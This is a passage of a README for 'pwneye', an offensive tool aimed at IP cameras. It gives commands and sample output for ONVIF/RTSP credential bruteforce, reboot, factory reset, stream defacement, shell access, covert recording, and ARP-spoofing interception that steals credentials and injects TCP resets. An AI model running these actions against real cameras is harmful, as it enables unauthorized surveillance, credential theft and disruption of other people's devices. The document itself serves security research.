<p align="center">
  <img src="assets/logo.png" alt="pwneye logo">
</p>

<p align="center">
  <img src="https://img.shields.io/badge/version-1.5.0-red" alt="version 1.5.0">
  <img src="https://img.shields.io/badge/codename-panopticon-black" alt="codename panopticon">
  <img src="https://img.shields.io/badge/python-3.10%2B-blue" alt="Python 3.10+">
  <img src="https://img.shields.io/badge/platform-macOS%20%7C%20Linux-lightgrey" alt="macOS and Linux">
  <a href="LICENSE.md"><img src="https://img.shields.io/badge/license-GPLv3-blue" alt="GNU GPL v3.0"></a>
</p>

`pwneye` is a focused and portable offensive security tool for working with IP cameras that expose **ONVIF** and **RTSP** services, aiming to give security researchers and hackers an easy way to handle discovery, authentication testing, metadata collection, stream validation, recording, and follow-up actions from a single CLI workflow.

Some of the capabilities currently supported include:

- Local network **ONVIF discovery** via WS-Discovery
- ONVIF authentication and **multithreaded bruteforce** with single credentials or username/password files
- ONVIF post-auth enumeration of device information, configured users, network configuration, media profiles, and RTSP stream URIs
- Camera **reboot**, factory **reset**, and **interactive shell access** via ONVIF
- ONVIF PTZ movement from both the CLI and the dedicated viewer
- **Stream deface and restore** support via ONVIF
- RTSP port detection and **banner-based vendor identification**
- Vendor-aware RTSP bruteforce with **450+ built-in vendor credential / connection-string profiles**, plus manual vendor and manual connection string support
- Multithreaded RTSP bruteforce with live progress output
- **RTSP multi-channel handling** with automatic detection, guided enumeration, and interactive channel selection
- Dedicated **live preview client** with zoom and fast channel switching for DVR/NVR-style targets
- RTSP stream validation, live preview via `ffplay`, recording via `ffmpeg`, and snapshot capture
- ARP-based **RTSP interception** to capture credentials or mirror live streams between a camera and a viewer
- Per-target caching of successful ONVIF and RTSP findings under `~/.pwneye`

## Demo

https://github.com/user-attachments/assets/6913632b-326d-455e-aa0d-be6bf9b3e66c

## Table of Contents

- [Installation and Updates](#installation-and-updates)
  - [pipx](#pipx)
  - [Python](#python)
  - [External Dependencies](#external-dependencies)
- [Getting Started](#getting-started)
- [ONVIF](#onvif)
  - [What ONVIF Gives You](#what-onvif-gives-you)
  - [Enumerating the Local Network](#enumerating-the-local-network)
  - [Bruteforcing Credentials](#bruteforcing-credentials)
  - [Rebooting a Camera](#rebooting-a-camera)
  - [Resetting a Camera](#resetting-a-camera)
  - [Moving the Camera](#moving-the-camera)
  - [Defacing a Stream](#defacing-a-stream)
  - [Undefacing a Stream](#undefacing-a-stream)
  - [Getting a shell](#getting-a-shell)
- [RTSP](#rtsp)
  - [What RTSP Gives You](#what-rtsp-gives-you)
  - [Identifying the Vendor](#identifying-the-vendor)
  - [RTSP Bruteforce](#rtsp-bruteforce)
  - [Multi-Channel Streams](#multi-channel-streams)
  - [Streaming, Recording, and Snapshots](#streaming-recording-and-snapshots)
  - [RTSP Interception](#rtsp-interception)
    - [How it works](#how-it-works)
    - [Basic usage](#basic-usage)
    - [Capturing credentials only](#capturing-credentials-only)
    - [Viewing the stream without credentials](#viewing-the-stream-without-credentials)
    - [Limitations and safety](#limitations-and-safety)
- [Tips & Tricks](#tips--tricks)
- [Acknowledgements](#acknowledgements)
- [Safety](#safety)
- [License](#license)

## Installation and Updates

### pipx

Install `pwneye` as a system-wide CLI command from GitHub:

```bash
pipx install git+https://github.com/Hackerest/pwneye.git
pwneye --help
```

Uninstall it:

```bash
pipx uninstall pwneye
```

Update `pwneye` directly from the tool:

```bash
pwneye --update
```

Example output with illustrative versions:

```text
[info] Checking for updates...
[warning] You are running version 1.4.0, but version 1.4.1 is available (https://github.com/hackerest/pwneye/releases)
[info] Updating pwneye via pipx...
[success] pwneye updated from 1.4.0 to 1.4.1
```

`--update` checks for a newer release before upgrading the pipx installation
currently running. If you are already on the latest version, it says so and
exits. If an update is available and you run pwneye from a clone
or another installation method, it prints a warning and links back to these
instructions. `--check-updates` only checks for releases.

You can also update directly with `pipx upgrade pwneye`.

### Python

```bash
git clone https://github.com/Hackerest/pwneye
cd pwneye
python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt
python3 pwneye.py --help
```

Upgrade it later from the same GitHub source:

```bash
cd pwneye
git pull
source .venv/bin/activate
pip install -r requirements.txt
```

### External Dependencies

The following tools are expected in `PATH` depending on the mode you use:
- `ffplay`
- `ffprobe`
- `ffmpeg` for recording

| Platform | Install command |
| --- | --- |
| macOS (Homebrew) | `brew install ffmpeg` |
| Ubuntu / Debian | `sudo apt update && sudo apt install ffmpeg` |
| Fedora | `sudo dnf install ffmpeg ffmpeg-free` |
| Arch Linux | `sudo pacman -S ffmpeg` |
| openSUSE | `sudo zypper install ffmpeg` |

## Getting Started

Use these as the fastest entry points into the tool. The goal here is not to document every flag, but to show the most useful ways to start working with a camera depending on what you already know.

Start from the default full workflow when you have a single target and want `pwneye` to do the protocol selection work for you:

```bash
pwneye -t 192.168.1.135
```

Start from ONVIF discovery when you are on the same local network and want to identify devices, vendors, and stream clues before touching RTSP:

```bash
pwneye --discover
```

Start directly from RTSP when ONVIF is irrelevant, unavailable, or you already know what you want to test:

```bash
pwneye -t 192.168.1.135 --skip-onvif
```

Start from known or suspected credentials when you want to reduce noise and validate access quickly:

```bash
pwneye -t 192.168.1.135 --username admin --password admin
pwneye -t 192.168.1.135 --username admin --password ~/wordlists/passwords.txt
pwneye -t 192.168.1.135 --username ~/wordlists/users.txt --password admin123
```

Omitting a credential option allows pwneye to select credentials from its normal sources (including the knowledge base). Passing `''` explicitly fixes that field to an empty value instead:

```bash
pwneye -t 192.168.1.135 --skip-onvif -u admin -p ''
pwneye -t 192.168.1.135 --skip-onvif -u '' -p ''
pwneye -t 192.168.1.135 --skip-rtsp -ou admin -op ''
```

This applies to both RTSP (`-u`, `-p`) and ONVIF (`-ou`, `-op`). Explicit credentials, including empty ones, take precedence over cached credentials. A missing field still follows the normal credential-selection flow. Blank lines in wordlist files are ignored as before. After unsuccessful explicit ONVIF authentication, expanding to common credentials still requires confirmation.

Start from a known path or a path template when you already have a stream clue and want tight control over RTSP requests:

```bash
pwneye -t 192.168.1.135 --skip-onvif -cn "/live/ch00_0"
pwneye -t 192.168.1.135 --skip-onvif -cn '/cam/realmonitor?channel={channel}&subtype=0'
```

Start from evidence collection once a working stream is found:

```bash
pwneye -t 192.168.1.135 --snapshot
pwneye -t 192.168.1.135 --record
```

Useful flags to keep in mind:
- `--vendor VENDOR`: reduce RTSP requests when the device family is already known
- `-cn, --connection-string PATH`: try a known RTSP path or a file containing candidate paths
- `--multi-channel`: prefer channel-based RTSP paths when you suspect a DVR/NVR-style target
- `--threads N`: control concurrency for ONVIF and RTSP bruteforce
- `--skip-onvif` / `--skip-rtsp`: focus on one protocol only
- `-srt, --skip-reachability`: skip the initial ping-based reachability check and its confirmation prompt; protocol/port checks and post-action checks remain enabled
- `--no-cache`: do not read from or write to cache
- `--fresh`: ignore cache reads but still write new findings

When `pwneye` is launched through `sudo` (for example for RTSP interception), the runtime directory is resolved from the invoking user via `SUDO_USER`. Cache, recordings, and snapshots therefore stay under that user's `~/.pwneye` instead of the root account's home, and files created while running as root are handed back to the invoking user. You can override the runtime directory explicitly with the `PWNEYE_HOME` environment variable.

## ONVIF

ONVIF is the management and control side of the camera world. In practice, it is useful for discovery, authentication, metadata extraction, media profile enumeration, stream URI retrieval, and device actions such as rebooting.

In `pwneye`, ONVIF is usually the protocol that gives the richest post-auth context, the cleanest path to understanding what a camera exposes, and, when the authenticated account has enough privileges, access to real administrative actions on the device.

### What ONVIF Gives You

When a camera exposes ONVIF, `pwneye` can use it to:

- discover cameras on the local network via WS-Discovery
- test ONVIF authentication using fixed credentials or files
- extract manufacturer and device metadata
- retrieve RTSP stream URIs exposed by the device
- enumerate useful post-auth context before touching RTSP more aggressively
- request an authenticated reboot with `--reboot`
- request an authenticated factory reset with `--reset`
- move a PTZ-capable camera from the CLI or from the dedicated viewer
- open an authenticated interactive shell with `--shell`
- deface the stream via ONVIF with `--deface`
- restore the last saved deface profile with `--undeface`

### Enumerating the Local Network

Use WS-Discovery to identify ONVIF-capable devices on the local network:

```
pwneye --discover

[info] Starting continuous ONVIF discovery on the target network
[warning] No network interface was specified. Using en0 (subnet 192.168.1.0/24) for discovery
[success] Discovered 1 new ONVIF device(s) on the target network
[info] Saved ONVIF discovery data to cache for 192.168.1.135 (Tenda)

   Host: 192.168.1.135
   Port: 80
   Protocol: http
   Types: Device
   XAddrs: http://192.168.1.135:80/onvif/device_service
   Manufacturer: Tenda
   Name: CP3Pro
   Hardware: CP3Pro
   MAC: XX:XX:XX:XX:XX:XX
   Country: China
   Profiles: Streaming
   Capabilities: NetworkVideoTransmitter, ptz, video_encoder, audio_encoder

[success] ONVIF discovery stopped by user after identifying 1 device(s)
```

The discovery loop keeps probing every few seconds, prints only newly discovered devices, and can be stopped with `CTRL-C`.

To continuously cycle through all configured non-loopback IPv4 interfaces:

```text
pwneye --discover all

[info] Starting continuous ONVIF discovery on the target network
[info] Network interfaces identified for ONVIF discovery:

   en0: 192.168.1.0/24
   utun8: 10.2.0.0/24

[info] Cycling through 2 network interface(s) until CTRL-C
⠸ Discovering ONVIF devices on en0 (subnet 192.168.1.0/24) [1/2] (pass 1) - CTRL-C to stop...
⠸ Discovering ONVIF devices on utun8 (subnet 10.2.0.0/24) [2/2] (pass 1) - CTRL-C to stop...
⠸ Discovering ONVIF devices on en0 (subnet 192.168.1.0/24) [1/2] (pass 2) - CTRL-C to stop...
```

These lines illustrate successive updates of the same live status line. Interfaces are selected when discovery starts, and the loop repeats until `CTRL-C`. Results include the discovery interface; the same IP seen on different interfaces is not silently merged. A VPN must transport WS-Discovery multicast for discovery across it to work: selecting an interface does not perform a unicast subnet scan.

You can also force discovery through a specific network interface:

```bash
pwneye --discover en0
pwneye --discover eth0
```

When no interface is specified, `pwneye` automatically chooses the default outbound interface and tells you which target subnet it is using for WS-Discovery.

### Bruteforcing Credentials

Run ONVIF-only bruteforce with a fixed username and a password file:

```
pwneye -t 192.168.1.135 -ou admin -op ~/wordlists/rockyou-short.txt --skip-rtsp --threads 5

[info] Checking if the target (192.168.1.135) is reachable...
[info] The target seems to be reachable
[info] Trying ONVIF authentication using user-provided credentials...
[success] 192.168.1.135 supports ONVIF on port 80
[warning] Unable to authenticate via ONVIF using provided credentials
[>] Do you want to extend the test to common ONVIF credentials? [(y)es/(n)o] (default: y): 
[info] No explicit ONVIF credentials specified, trying common ONVIF credentials...
[info] Trying ONVIF authentication using common username(s) and password(s)...
[success] 192.168.1.135 supports ONVIF on port 80
⠼ [  7%] [ 7/99] Trying ONVIF on 192.168.1.135:80 with camera:12345
```

Useful options:
- `--skip-onvif`: skip ONVIF detection and enumeration
- `-oP, --onvif-port PORT`: test a specific ONVIF port
- `-ou, --onvif-username USER`: ONVIF username or file with one username per line
- `-op, --onvif-password PASS`: ONVIF password or file with one password per line

If `-ou` and `-op` are not specified, `pwneye` automatically falls back to its built-in common ONVIF usernames and passwords.

`pwneye` caches successful ONVIF credentials per target under `~/.pwneye/cache` and reuses them on future runs unless you use `--fresh` or `--no-cache`.

### Rebooting a Camera

If ONVIF authentication succeeds, you can request a reboot directly:

```
pwneye -t 192.168.1.135 --reboot

[info] Found cached ONVIF/RTSP credential(s) for 192.168.1.135
[info] Checking if the target (192.168.1.135) is reachable...
[info] The target seems to be reachable
[info] Trying cached ONVIF credentials for the target...
[success] 192.168.1.135 supports ONVIF on port 80
[success] ONVIF connection established using the following configuration:

   Port: 80
   ONVIF Username: admin
   ONVIF Password: Hackerest1

[warning] Requesting ONVIF system reboot...
[info] ONVIF reboot request sent
[info] Checking if the camera is still reachable...
[success] The device has been rebooted!
```

When `--reboot` is used, RTSP probing is skipped.

### Resetting a Camera

If ONVIF authentication succeeds, you can also request a factory reset directly:

```text
pwneye -t 192.168.1.135 --reset

[info] Found cached ONVIF/RTSP credential(s) for 192.168.1.135
[info] Checking if the target (192.168.1.135) is reachable...
[info] The target seems to be reachable
[info] Trying cached ONVIF credentials for the target...
[success] 192.168.1.135 supports ONVIF on port 80
[success] ONVIF connection established using the following configuration:

   Port: 80
   ONVIF Username: admin
   ONVIF Password: Hackerest1

[>] Do you really want to factory-reset the camera via ONVIF? [(y)es/(n)o] (default: n):
[warning] Requesting ONVIF factory reset...
[info] ONVIF factory reset request sent
[info] Checking if the camera is still reachable...
[warning] The ONVIF factory reset request was sent, but the target still appears to be reachable. Please verify manually that the reset was completed.
```

**Warning**: this operation may be irreversible and can wipe the current device configuration, credentials, and network settings. Use `--reset` only when you fully understand the impact and are explicitly authorized to perform it.

As with `--reboot`, when `--reset` is used, RTSP probing is skipped.

### Moving the Camera

If the target exposes PTZ controls through ONVIF, `pwneye` can move the camera both from the terminal and from the dedicated live viewer.

From the CLI, use `--move` with `direction,duration`. The flag can be repeated, and the requested moves are executed in sequence while RTSP probing is skipped:

```bash
pwneye -t 192.168.1.135 --move right,2
pwneye -t 192.168.1.135 --move right,2 --move up,1 --move down,3
pwneye -t 192.168.1.135 --move r,2 --move u,1 --move d,3
```

Accepted directions are:

- `left` or `l`
- `right` or `r`
- `up` or `u`
- `down` or `d`

Example:

```text
pwneye -t 192.168.1.135 --move r,2 --move u,1

...
[info] Trying cached ONVIF credentials for the target...
...
[success] ONVIF connection established using the following configuration:
...

[info] Requesting ONVIF PTZ move to right for 2.00 second(s)...
[info] The ONVIF move command was accepted
[info] Requesting ONVIF PTZ move to up for 1.00 second(s)...
[info] The ONVIF move command was accepted
[success] The camera has been moved!
```

Inside the dedicated viewer, if PTZ is supported, the focused view also lets you move the camera interactively with `W`, `A`, `S`, and `D`. This is useful when you already have a working stream and want direct visual feedback while adjusting the device.

### Defacing a Stream

If ONVIF authentication succeeds, `pwneye` can also try to deface the stream directly:

```bash
pwneye -t 192.168.1.135 --deface "THIS CAMERA IS EXPOSED"
```

What `--deface` does, in short:

- it first checks whether the target supports stream darkening through ONVIF Imaging
- it also checks whether the target exposes reusable ONVIF text layers
- if both are available, `pwneye` performs a full deface
- if only one side is available, `pwneye` warns the user and offers a partial deface instead
- before changing anything, `pwneye` saves a restore profile for the target under `~/.pwneye/cache`

The implementation is intentionally conservative and vendor-friendly:

- for the darkening step, `pwneye` lowers supported imaging controls such as brightness, contrast, and saturation instead of relying on vendor-specific tricks
- for the text step, `pwneye` reuses existing writable ONVIF text layers rather than creating or deleting new OSD entries
- this makes the feature more compatible across different camera families, even if the final visual result still depends on the firmware

Example:

```text
pwneye -t 192.168.1.135 --deface "THIS CAMERA IS EXPOSED"

[info] Found cached ONVIF/RTSP credential(s) for 192.168.1.135
[info] Checking if the target (192.168.1.135) is reachable...
[info] The target seems to be reachable
[info] Trying cached ONVIF credentials for the target...
[success] 192.168.1.135 supports ONVIF on port 80
[success] ONVIF connection established using the following configuration:

   Port: 80
   ONVIF Username: admin
   ONVIF Password: Hackerest1

[info] Inspecting ONVIF deface capabilities...
[info] The target supports ONVIF deface
[>] Do you want to proceed with the deface attempt? [(y)es/(n)o] (default: n): y
[warning] Trying to deface the target stream with THIS CAMERA IS EXPOSED
[info] A backup profile is being created for future restorations...
[success] Backup profile saved successfully to /Users/user/.pwneye/cache/192.168.1.135.yaml
[info] Trying to darken the stream...
[success] The stream was darkened successfully
[info] Trying to replace the current on-stream text with THIS CAMERA IS EXPOSED
[info] Verifying the text update...
[success] The target stream has been defaced!
[info] To restore the previous configuration, run the tool again with --undeface
```

Sample result:

![Deface placeholder](assets/deface.png)

### Undefacing a Stream

If a previous `--deface` run saved a restore profile for the target, `pwneye` can use it to restore the original ONVIF state:

```bash
pwneye -t 192.168.1.135 --undeface
```

What `--undeface` does, in short:

- it looks for a previously saved deface restore profile in the target cache entry
- if no profile exists, it stops immediately with an error
- if a profile exists, it tries to restore the original Imaging settings and the original writable text layers
- as with `--deface`, the final result may be full or partial depending on what the target allows through ONVIF

The restore profile is not deleted after a successful `--undeface`. It stays in cache until a future `--deface` overwrites it with a newer profile.

Example:

```text
pwneye -t 192.168.1.135 --undeface

[info] Found cached ONVIF/RTSP credential(s) for 192.168.1.135
[info] Checking if the target (192.168.1.135) is reachable...
[info] The target seems to be reachable
[info] Trying cached ONVIF credentials for the target...
[success] 192.168.1.135 supports ONVIF on port 80
[success] ONVIF connection established using the following configuration:

   Port: 80
   ONVIF Username: admin
   ONVIF Password: Hackerest1

[info] Looking for a saved deface profile for this target...
[info] A saved deface profile was found at /Users/user/.pwneye/cache/192.168.1.135.yaml
[>] Do you want to proceed with the undeface attempt? [(y)es/(n)o] (default: n): y
[warning] Trying to restore the target stream...
[info] Trying to restore the original stream brightness profile...
[success] The original stream brightness profile was restored successfully
[info] Trying to restore the original on-stream text...
[success] The original on-stream text was restored successfully
[success] The target stream has been restored!
```

### Getting a shell

If ONVIF authentication succeeds, `pwneye` can also drop you into an interactive ONVIF shell directly.
This is useful when you want to inspect services, call methods manually, explore capabilities, or test target-specific operations without leaving the current workflow.

Example:

```text
pwneye -t 192.168.1.135 --shell

[info] Found cached ONVIF/RTSP credential(s) for 192.168.1.135
[info] Checking if the target (192.168.1.135) is reachable...
[info] The target seems to be reachable
[info] Trying cached ONVIF credentials for the target...
[success] 192.168.1.135 supports ONVIF on port 80
[success] ONVIF connection established using the following configuration:

   Port: 80
   ONVIF Username: admin
   ONVIF Password: Hackerest1

[info] Opening the interactive ONVIF shell...

This feature is powered by https://github.com/nirsimetri/onvif-python (leave it a ⭐!)
Use TAB for completion and help for commands.

admin@192.168.1.135:80 > ls
analytics     events        media2        pullpoint     ruleengine    capabilities  help          store         cls           debug         pwd           type
deviceio      imaging       notification  recording     search        caps          exit          rm            clear         ls            shortcuts
devicemgmt    media         ptz           replay        subscription  services      quit          show          info          cd            desc
```

## RTSP

RTSP is the streaming side of the camera world. It is the protocol that usually gives you the live video path, but it is also the most fragmented one: vendors use different paths, channel conventions, authentication quirks, and banner formats.

In `pwneye`, RTSP handling is built around port discovery, banner grabbing, vendor-aware path selection, bruteforce orchestration, stream validation, preview, and recording.

### What RTSP Gives You

RTSP is the part of the workflow that confirms whether you can really access a stream. In `pwneye`, that means:

- detecting RTSP on common or user-specified ports
- grabbing banners and trying to identify the vendor automatically
- bruteforcing credentials against vendor-aware or user-provided paths
- validating working streams before opening them
- recording streams or capturing snapshots for evidence
- enumerating multiple channels when the target behaves like a DVR or NVR

### Identifying the Vendor

`pwneye` will try to identify the RTSP vendor automatically through RTSP banner grabbing before falling back to broader path enumeration.

If automatic banner-based identification fails and you already know the vendor from prior analysis, you can pass it directly to reduce the number of requests significantly:

```bash
pwneye -t 192.168.1.135 --vendor tenda
```

You can also fetch only the RTSP banner and exit:

```
pwneye -t 192.168.1.135 --skip-onvif --banner

...
[info] RTSP service detected on port(s): 554
[success] RTSP banner on port 554: Hipcam RealServer/V1.0
```

Useful options:
- `--skip-rtsp`: skip RTSP detection and bruteforce
- `-P, --rtsp-port PORT`: test a specific RTSP port
- `--vendor VENDOR`: force a vendor from the RTSP database
- `--list-vendors`: print the vendors supported by the RTSP knowledge base and exit
- `--protocol tcp|udp`: choose RTSP transport, default is `tcp`
- `--timeout SECONDS`: override the timeout for both RTSP port discovery and stream probes. Without this option, port discovery uses `5` seconds and stream probes use `10` seconds. Each port check shares one timeout budget across TCP connection, OPTIONS transmission and response reception (system DNS resolution may take additional time).

### RTSP Bruteforce

ONVIF and RTSP bruteforce display a **bold percentage and completed/total counter** in the live status line, based on completed combinations in the current phase (not requests started). Both fields are right-aligned with spaces: the percentage reserves three digits, and the counter width is determined from the phase total at its first update. For example:

```text
⠸ [  7%] [ 530/7560] Trying rtsp://admin:admin@192.168.1.135:554/live/ch00_0
```

The progress values in these examples are illustrative. Each phase starts at `0%` with zero completed combinations; a successful early match stops scanning without artificially advancing to `100%`. Internal retries do not count as additional combinations. Padding keeps the attempt text in the same column throughout each phase, without leading zeroes.

Bruteforce RTSP with fixed credentials:

```bash
pwneye -t 192.168.1.135 --username admin --password admin
```

Rotate only usernames with a fixed password:

```bash
pwneye -t 192.168.1.135 --password 'SuperSecretPass' --vendor hikvision --threads 10
```

Try a single user-provided RTSP connection string:

```bash
pwneye -t 192.168.1.135 --skip-onvif -cn "/11"
pwneye -t 192.168.1.135 --skip-onvif -cn "/cam/realmonitor?channel=1&subtype=0"
```

Load candidate connection strings from file:

```bash
pwneye -t 192.168.1.135 --skip-onvif -cn paths.txt
```

Combine a manual path with fixed credentials:

```bash
pwneye -t 192.168.1.135 --skip-onvif -u admin -p admin -cn "/live/ch00_0"
```

Prefer multi-channel paths when the target is likely a DVR/NVR:

```bash
pwneye -t 192.168.1.135 --skip-onvif --multi-channel
```

Useful options:
- `-u, --username USER`: RTSP username or file with one username per line
- `-p, --password PASS`: RTSP password or file with one password per line
- `-cn, --connection-string PATH`: RTSP connection string or file with one connection string per line
- `--multi-channel`: prefer RTSP multi-channel connection strings when available
- `--threads N`: number of concurrent threads used by the bruteforce engine

If `-u` and `-p` are not specified, `pwneye` automatically falls back to its built-in common RTSP usernames and passwords.

`pwneye` caches successful RTSP credentials and validated stream metadata per target under `~/.pwneye/cache`.

Cache behavior:
- default: reuse cached valid findings before running a fresh bruteforce
- `--fresh`: ignore cached results but still update cache with new findings
- `--no-cache`: disable both cache reads and cache writes

### Multi-Channel Streams

Some cameras, DVRs, and NVRs expose multiple logical RTSP channels instead of a single static path. Typical examples include templates such as:

```text
rtsp://IP:554/?chID=1&streamType=main&linkType=tcp
rtsp://IP:554/cam/realmonitor?channel=1&subtype=0
```

`pwneye` can detect this automatically while probing RTSP, including through vendor-based RTSP knowledge, but you can also steer the process explicitly:

- `--multi-channel` tells `pwneye` to prefer channel-based RTSP paths from the knowledge base
- `--connection-string` lets you provide your own channel template, including placeholders such as `{channel}`
- the same template logic also works when the connection strings come from file
- once multiple channels are found, `pwneye` can open either a single feed or a dedicated multi-channel viewer in one window

Examples:

```bash
pwneye -t 192.168.1.135 --skip-onvif --multi-channel
pwneye -t 192.168.1.135 --skip-onvif -cn '/cam/realmonitor?channel={channel}&subtype=0'
pwneye -t 192.168.1.135 --skip-onvif -cn channel_paths.txt
```

Sample output:

```text
[info] Checking whether the target appears to support RTSP channel enumeration...
[info] The target appears to support RTSP channel enumeration
[info] Enumerating RTSP channels using the validated connection template...
[info] Press CTRL-C to stop channel enumeration and choose from the channels found
[success] RTSP channel 2 is valid
[success] RTSP channel 3 is valid
[warning] RTSP channel enumeration interrupted by user. Using the channels discovered so far

   [0] Open all discovered channels in a dedicated client
   [1] Channel 1: rtsp://192.168.1.135:554/cam/realmonitor?channel=1&subtype=0
   [2] Channel 2: rtsp://192.168.1.135:554/cam/realmonitor?channel=2&subtype=0
   [3] Channel 3: rtsp://192.168.1.135:554/cam/realmonitor?channel=3&subtype=0

[>] Select channel (CTRL-C to exit):
```

Before enumerating, pwneye silently probes a few unlikely channel IDs. If at least two return a stream, the target may be ignoring the channel parameter: a warning is printed and you are asked whether to continue anyway (default: `n`). Declining retains only the original validated stream; accepting continues the existing enumeration. Timeouts or other inconclusive responses do not prove that enumeration is supported; a warning is shown and the existing enumeration continues. This is a heuristic, not a guarantee that each accepted channel is a distinct camera. Use `--fresh` to recheck previously cached channel lists.

If you choose `Open all discovered channels`, `pwneye` launches a dedicated multi-channel client that keeps all discovered streams inside a single window. Each feed is shown in the mosaic as a live preview, and clicking a tile promotes that channel to a larger focused view with a simple `Back` action to return to the grid.

<p align="center">
  <img src="assets/dvr-demo.png" alt="pwneye dedicated multi-channel client demo">
</p>

By default, live RTSP preview uses the dedicated `pwneye` client. If you prefer the classic system-player workflow instead, you can add `--legacy` to open the validated stream with `ffplay`.

When the dedicated client is open, you can also trigger **Snapshot** and **Record** directly from the focused view without leaving the GUI. This is useful when you want to inspect a feed first and only then decide to save a still image or start recording evidence.

### Streaming, Recording, and Snapshots

Open a validated stream with live preview:

```bash
pwneye -t 192.168.1.135 --vendor tenda
```

Record a validated RTSP stream with preview:

```bash
pwneye -t 192.168.1.135 --record
pwneye -t 192.168.1.135 --record living-room.mp4
```

Capture a snapshot instead of a full recording:

```bash
pwneye -t 192.168.1.135 --snapshot
pwneye -t 192.168.1.135 --snapshot living-room.jpg
```

Record without opening the preview window:

```
pwneye -t 192.168.1.135 --record living-room.mp4 --no-video

...
[info] Recording RTSP stream to /Users/user/.pwneye/recordings/192.168.1.135/2026-04-14_20-25-03.mp4
[info] Press CTRL-C to stop the recording
[warning] Retrying MP4 finalization in compatibility mode (transcoding)...
[success] Recording saved to /Users/user/.pwneye/recordings/192.168.1.135/2026-04-14_20-25-03.mp4 (5.75 MB)
```

Recording behavior:
- `--record [OUTPUT.mp4]`: record the validated RTSP stream; if omitted, a timestamped file is created under `~/.pwneye/recordings`
- `--snapshot [OUTPUT.jpg]`: save a still frame from the validated RTSP stream; if omitted, a timestamped file is created under `~/.pwneye/snapshots`
- `--no-video`: skip live preview and decoding
- the dedicated viewer also exposes `Snapshot` and `Record` actions directly in the focused view
- default recordings are stored under `~/.pwneye/recordings/<target>/`
- default snapshots are stored under `~/.pwneye/snapshots/<target>/`

### RTSP Interception

RTSP interception places `pwneye` between a camera and an existing RTSP viewer using full-duplex ARP spoofing. Instead of guessing credentials or paths, it observes a real RTSP session, captures the authentication handshake, and can mirror the live media into the dedicated client without needing the camera password.

The interception workflow always skips ONVIF and normal RTSP probing. It is intended for local IPv4 networks where `pwneye` runs as root (raw ARP packets and IPv4 forwarding control are required) and the camera and viewer share the same L2 broadcast domain.

<p align="center">
  <img src="assets/arp_spoof.png" alt="pwneye RTSP interception diagram">
</p>

#### How it works

1. **ARP setup.** In targeted mode (`-t TARGET`) `pwneye` resolves the camera, the viewer, the selected interface and the real MAC addresses involved. With `--viewer HOST` it poisons the viewer's ARP entry for the camera and the camera's ARP entry for the viewer. With `--viewer '*'` it scans the subnet for live hosts and poisons discovered local hosts toward the camera, plus the camera toward them, while skipping the default gateway. The ARP watcher stays active after focusing and always answers ARP requests for the camera with the poisoned mapping, so later resolutions cannot bypass the MITM. Focusing is immediate and non-blocking (pending host restorations run in the background), and a new RTSP TCP connection from a local host triggers focusing as early as the SYN packet. In whole-network mode (no `-t`) `pwneye` scans the local subnet and installs full-duplex pairwise ARP poisoning between all discovered local hosts, skipping the gateway and its own addresses; the ARP watcher answers requests for local peers and poisons newly observed host pairs, while the RTSP analyzer tracks every camera and viewer session on the subnet. Camera cloud/internet flows are ignored by the RTSP analyzer.
2. **Traffic forwarding.** IPv4 forwarding is enabled temporarily so packets continue flowing through the laptop between the endpoints. The TUI shows a live spinner with the active interface, discovered host count and observed RTSP sessions.
3. **Session tracking.** A BPF listener parses the RTSP handshake (`OPTIONS`, `DESCRIBE`, `SETUP`, `PLAY`), the SDP response, the negotiated `Transport` (UDP or TCP interleaved), and the `Authorization` headers. The first RTSP traffic from a viewer produces an highlighted observation; in targeted `--viewer '*'` mode `pwneye` immediately narrows the ARP poisoning to that viewer only and restores the other hosts. In whole-network mode all discovered camera/viewer pairs remain tracked so multiple cameras and viewers can be intercepted, but unrelated local traffic is ignored: mid-stream RTP/TCP warnings (and `--force-reconnect`) require RTSP control evidence or a tracked session, so RTP-like traffic between non-camera devices (for example Amazon Echo/Alexa calls) is not classified as camera media or reset.
4. **Credential capture.** `Basic` credentials are decoded directly from the `Authorization` header. `Digest` challenges are preserved as raw material (username, realm, nonce, URI, method, response, algorithm, qop/nc/cnonce) without any built-in cracking. Captured credentials are printed as they arrive; with the default mode interception keeps running and mirroring stays enabled.
5. **Stream mirroring.** `pwneye` clones the active session: it rewrites the captured SDP toward a local UDP port, copies the camera RTP packets (UDP or TCP interleaved) into that local sink, and opens the regular dedicated viewer. UDP captures are de-duplicated (packets forwarded by the kernel can be observed twice), IPv4-fragmented RTP datagrams are reassembled, RTCP control packets are ignored, and track selection prioritizes the RTP payload type/ports so multi-track UDP/TCP sessions remain reliable even when a SETUP response or transport mapping was missed. The initial RTP is buffered only until the viewer relay is ready and then flushed immediately, so playback starts cleanly without accumulating latency backlog. The local SDP exposed to the viewer relay contains only the active negotiated video track (other SDP audio/video/application tracks are omitted, so multi-track/dual-video cameras cannot select the wrong stream or stall probing), and its H.264 output uses a short GOP for fast recovery. No packets are injected toward the camera and the original viewer keeps playing. When the mirror viewer closes, interception stays active until CTRL-C unless `--exit-on-success` was used. In continuous mode, if additional viewers connect to a camera that is already being mirrored, duplicate streams for that camera are ignored instead of opening another viewer.
6. **Cleanup.** On exit, CTRL-C, SIGTERM, or SIGHUP, `pwneye` warns that it is restoring the network, sends corrective ARP replies/requests repeatedly (with both station-source and targeted legitimate-source Ethernet frames) while IPv4 forwarding is still active, verifies in targeted mode that camera/viewer traffic is no longer arriving at our MAC (waiting with a live status up to a bounded timeout), restores the previous forwarding state, and removes temporary SDP/sink files. In whole-network mode every poisoned host pair is restored using batched ARP sends so cleanup stays fast and reliable even with many hosts. If a client still ignores the ARP correction until timeout, `pwneye` restores IPv4 forwarding anyway instead of leaving it enabled indefinitely.

This means the viewer session must be active **while** interception is running. Start playback after the spinner appears: DESCRIBE/SDP and SETUP are exchanged at the beginning of the session, so a stream started before `pwneye` was launched cannot be reconstructed without the handshake. With `--force-reconnect`, when active RTP media from a local viewer is detected without handshake/SDP (over UDP or TCP interleaved), `pwneye` focuses ARP interception on that viewer (in targeted mode) and injects forged TCP RST packets on the viewer's RTSP TCP control connection through the MITM, even if the session was just observed. This also works when RTP media is carried over UDP: the control channel is still TCP, so pwneye identifies the media transport, uses the RTSP control flow (port 554 or a relaxed camera/viewer TCP fallback) and waits/retries for up to 90 s if the control connection is idle when interception starts. If an already-active UDP video stream is detected before any RTSP control traffic, pwneye recognizes common H.264/H.265/video RTP payloads (while ignoring audio-like and unrelated RTP) and uses that as video evidence to trigger the reset once the control flow becomes visible. If an RTSP session is observed but no media stream can be captured shortly after (for example because the handshake started before interception or a response/media packet was missed), pwneye also resets that 